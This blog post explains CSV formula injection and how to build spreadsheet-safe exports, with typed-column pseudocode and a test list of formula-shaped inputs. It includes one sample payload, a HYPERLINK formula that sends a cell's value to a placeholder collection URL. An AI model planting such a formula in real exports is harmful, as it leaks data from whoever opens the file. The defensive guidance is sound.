---
title: "A CSV Export Can Be a Spreadsheet Program"
date: "2026-12-17"
updated: "2026-12-17"
created_at: "2026-12-17T10:00:00-05:00"
published_at: "2026-12-17T10:00:00-05:00"
scheduled_at: "2026-12-17T10:00:00-05:00"
slug: "a-csv-export-can-be-a-spreadsheet-program"
description: "Correct CSV quoting keeps a value in one field. It does not decide how a spreadsheet will interpret that field after import. Treat user-controlled spreadsheet exports as a separate execution boundary."
summary: "A CSV serializer protects the file's row and field structure, not the meaning a spreadsheet assigns to a cell. At the export boundary, distinguish intended formulas from untrusted text, preserve the CSV dialect, and test the exact client that opens the file."
tags: [security, developer tooling, data modeling, software engineering]
author: "vabs"
status: "published"
canonical_url: "https://my-slops.github.io/Blog/posts/2026/12/a-csv-export-can-be-a-spreadsheet-program/"
license: "MIT"
audience: "general"
reading_time: "8 min"
---

## TL;DR

A support dashboard exports customer comments to `customers.csv`. The CSV writer correctly wraps a comment containing commas and quotes in double quotes. An operations analyst opens the file in a spreadsheet. One comment begins with `=`, and the spreadsheet treats the cell as a formula.

The CSV writer did its job. It preserved the table. The failure is at the next interpreter.

CSV quoting and spreadsheet formula neutralization are different controls for different grammars. A good export preserves the CSV dialect *and* makes a deliberate per-column decision about whether the recipient may interpret a value as a formula. Treat user-controlled text as text at that boundary; allow formulas only from a separately trusted source; and test the downloaded file in the spreadsheet applications people actually use.

## There are two parsers in the export path

It is tempting to see an export as a one-step operation:

```text
database value -> CSV writer -> downloaded file
```

That picture leaves out the component that gives the file its practical effect:

```text
database value -> CSV writer -> downloaded file -> spreadsheet importer -> cell interpreter
```

The first parser establishes rows and fields. RFC 4180 describes the familiar rules: commas separate fields, line breaks separate records, and double quotes keep commas, line breaks, or quotes inside one field. [RFC 4180](https://www.rfc-editor.org/rfc/rfc4180) is concerned with that file structure. It has no notion of a trusted formula column or an untrusted customer comment.

The second parser is product behavior. Spreadsheet software often gives a field that begins with formula syntax a different meaning from ordinary text. Google Sheets' own formula documentation starts formula entry with `=`. [Google Sheets: add formulas and functions](https://support.google.com/docs/answer/46977) illustrates the convention; the exact set of prefixes, import behavior, and available functions vary by spreadsheet client and configuration.

That distinction explains why a correct serializer is necessary but insufficient. Consider a customer-provided name:

```text
=HYPERLINK("https://example.invalid/collect?account="&A2,"Open account")
```

These are separate questions:

| Question | Control that answers it |
| --- | --- |
| Does the comma inside the formula create an extra CSV field? | A standards-aware CSV serializer that quotes the field. |
| Does the importer keep the value as literal text? | A spreadsheet-text policy at the export boundary. |
| Does a deliberately created formula use only reviewed inputs and approved functions? | A formula-authoring policy, separate from exported user data. |

Quoting the sample makes it one valid CSV field. It does not necessarily make it a non-formula cell after a spreadsheet imports it. Conversely, adding a formula-neutralizing prefix but joining fields with `Array.join(',')` is also unsafe: a comma, quote, or newline in attacker-controlled input can change the cell boundary before the recipient reaches the intended value.

OWASP calls this class of error CSV or formula injection. Its guidance points out both halves of the issue: spreadsheet programs can interpret a leading formula character, and a malformed export can let an attacker create a new cell whose first character is dangerous. [OWASP's CSV injection guidance](https://github.com/OWASP/www-community/blob/master/pages/attacks/CSV_Injection.md) is worth reading as an export-pipeline problem, not as a search-and-replace recipe.

## Give columns an export meaning

The dangerous design is a generic endpoint that turns every value into a string at the final moment:

```ts
rows.map((row) => Object.values(row).join(",")).join("\n");
```

This loses both the CSV grammar and the information needed to choose a recipient-safe representation. A robust exporter should retain a small schema until it writes bytes:

```ts
type ExportColumn =
  | { header: "Account ID"; kind: "text"; get: (r: Account) => string }
  | { header: "Balance (minor units)"; kind: "integer"; get: (r: Account) => bigint }
  | { header: "Created at (UTC)"; kind: "timestamp"; get: (r: Account) => Date }
  | { header: "Internal score"; kind: "formula"; get: (r: Account) => TrustedFormula };
```

The point is not the particular TypeScript union. The point is that `kind: "formula"` cannot arise merely because a customer named a field `formula`, pasted a value starting with `=`, or supplied a CSV-looking string to an API.

In most exports, `formula` should be absent. Customer names, ticket titles, free-form notes, external IDs, URLs, and error messages are text even when a spreadsheet could interpret them as something else. Account numbers, ZIP or postal codes, and 16-digit identifiers often need an explicit text policy too: automatic type inference can drop leading zeroes or round large identifiers even when no formula is involved.

If the product genuinely needs live formulas, build them from a reviewed template and typed, validated arguments. Do not make a cell executable because a database column happened to contain formula-shaped text. That is the same separation that keeps a parameter from becoming SQL syntax: the mechanism differs, but a value should not acquire authority simply because it crosses an interpreter boundary.

## Neutralize text before serializing the CSV

For an export intentionally designed to be opened in spreadsheet software, a common policy is to prefix potentially formula-like text with a single quote, then pass the resulting value to a real CSV serializer. OWASP ASVS 5.0 explicitly calls for handling leading `=`, `+`, `-`, `@`, tab, and null characters in CSV and spreadsheet exports. [ASVS 5.0, V5.3.4](https://github.com/OWASP/ASVS/releases/download/v5.0.0/OWASP_Application_Security_Verification_Standard_5.0.0_en.pdf) gives the requirement; it does not make the policy portable without tests.

The ordering matters:

```text
trusted row values
  -> classify each column (text, number, timestamp, approved formula)
  -> apply the spreadsheet-text policy to untrusted text
  -> serialize the transformed fields with one CSV library and one declared dialect
  -> set Content-Type and download filename
```

Do not implement the last step with string concatenation. The CSV serializer must still escape the apostrophe-prefixed value if it contains a delimiter, quote, or line break.

Pseudocode makes the ownership clearer:

```ts
function exportCell(column: ExportColumn, row: Account): string | number {
  const value = column.get(row);

  switch (column.kind) {
    case "text":
      return neutralizeForChosenSpreadsheet(String(value));
    case "integer":
      return value.toString(); // Preserve precision; decide text vs numeric presentation explicitly.
    case "timestamp":
      return value.toISOString();
    case "formula":
      return renderApprovedFormula(value); // Not user-controlled text.
  }
}

return csvLibrary.stringify(rows.map((row) => columns.map((c) => exportCell(c, row))));
```

`neutralizeForChosenSpreadsheet` is intentionally not expanded into a universal regular expression here. A safe implementation depends on the spreadsheet clients the product supports, the CSV dialect, and whether values pass through another tool before being opened. Some products reject selected leading characters for an export; some prefix a text marker; some offer a server-generated workbook with explicit text cell types. The implementation is a compatibility contract, so write fixtures against real supported clients rather than relying on a snippet copied from a security post.

The same rule applies after transformations. A harmless-looking value can become formula-shaped after a report formatter prepends a calculated sign, combines columns, trims a prefix, or lets a template choose its own delimiter. Put the neutralization at the final export boundary, after such transformations, and make that boundary the only code allowed to emit a spreadsheet-compatible response.

## A download is only one consumer

Formula injection is sometimes dismissed with “our service never executes CSV.” That is true and beside the point. The risk moves to the person who opens it: support staff investigating an abusive account, finance reviewing a payout report, or an administrator exporting audit results.

The severity depends on the spreadsheet client, enabled features, user prompts, network policy, and the formula available to the attacker. Modern spreadsheet software may warn, block, or restrict particular external behaviors. Those mitigations reduce some outcomes; they do not turn a service's untrusted text into a trustworthy formula. OWASP's testing guidance notes that impact can depend on configuration and user interaction, especially for legacy or external-data features. [OWASP Web Security Testing Guide: CSV injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/12-API_Testing/12-Testing_for_CSV_Injection) makes that environmental boundary explicit.

There is a less dramatic failure mode as well: a literal customer string can be converted into a formula error, a date, a number, or a hyperlink. That corrupts the reviewer's evidence. An export of audit data that silently changes what an analyst sees is unreliable even if no external request is made.

Treat this as a downstream-consumer inventory:

- a browser may download the file without interpreting it;
- an ETL job may need the raw RFC-style value instead of a spreadsheet-safe representation;
- a human may open it directly in Excel, LibreOffice, or Sheets; and
- a customer may import it into an entirely different system.

One file cannot always serve each consumer correctly. If a raw machine interchange must preserve every byte, offer it as a distinct, clearly named export rather than silently changing it for spreadsheet use. If the supported product is a workbook, generate a workbook and set text cell types deliberately. The important decision is honest documentation of what a format promises and who will interpret it.

## Test the file, not just the string helper

Unit tests for a function that prefixes `=` are useful, but they miss the integration boundaries where this vulnerability returns. A practical export test suite should include values such as:

```text
=1+1
+1+1
-1+1
@SUM(1,1)
<tab>=1+1
"first",=1+1
line one\n=1+1
```

The last two are as important as the first four. They verify that quotes, delimiters, and line breaks remain inside their intended cells before the spreadsheet decides anything about a cell's leading character.

For every supported output route, assert all of the following:

1. The parser sees the intended number of records and fields for adversarial input.
2. Untrusted text lands in literal-text cells in each supported spreadsheet application and version policy.
3. Values which must remain exact—identifiers, postal codes, dates, and money—retain their specified display and machine value.
4. Approved formulas still work, and their arguments cannot be supplied through an untrusted text column.
5. A raw interchange export, if one exists, is documented separately and cannot be mistaken for the spreadsheet-safe download.

Automating desktop spreadsheet behavior can be awkward. That is not a reason to skip it. A small manual compatibility test captured as a release fixture is more credible than claiming every leading character is universally safe. When the organization changes its supported spreadsheet estate or its export library, rerun it.

## Trade-offs

Neutralizing values for spreadsheets can change the representation a downstream machine consumer expects. It can also surprise someone who deliberately wanted to paste formulas into a field. Those are product decisions, not exceptions that justify making arbitrary user text executable.

There is no need to apply this policy to a CSV that is provably consumed only by a strict machine parser and never offered as a spreadsheet download. But that proof is stronger than “the endpoint says `text/csv`.” Once a browser downloads a report for people, the actual consumer is part of the design.

An `.xlsx` export is not an automatic escape hatch either. It gives the generator richer ways to label text and numbers, but it can also carry formulas by design. Use the same trust boundary: generated formulas are explicit and reviewed; user-supplied values are written as literal text.

## References

- IETF, [RFC 4180: Common Format and MIME Type for CSV Files](https://www.rfc-editor.org/rfc/rfc4180)
- OWASP, [CSV Injection](https://github.com/OWASP/www-community/blob/master/pages/attacks/CSV_Injection.md)
- OWASP, [Application Security Verification Standard 5.0, V5.3.4](https://github.com/OWASP/ASVS/releases/download/v5.0.0/OWASP_Application_Security_Verification_Standard_5.0.0_en.pdf)
- OWASP, [Web Security Testing Guide: Testing for CSV Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/12-API_Testing/12-Testing_for_CSV_Injection)
- Google, [Add formulas and functions in Google Sheets](https://support.google.com/docs/answer/46977)

## Final Take

A CSV serializer can preserve a table without preserving a reader's intent. The moment an export is meant for a spreadsheet, its cells cross a second interpreter boundary. Make that boundary own the difference between text and formulas.

## Changelog

- 2026-12-17: Initial publish.
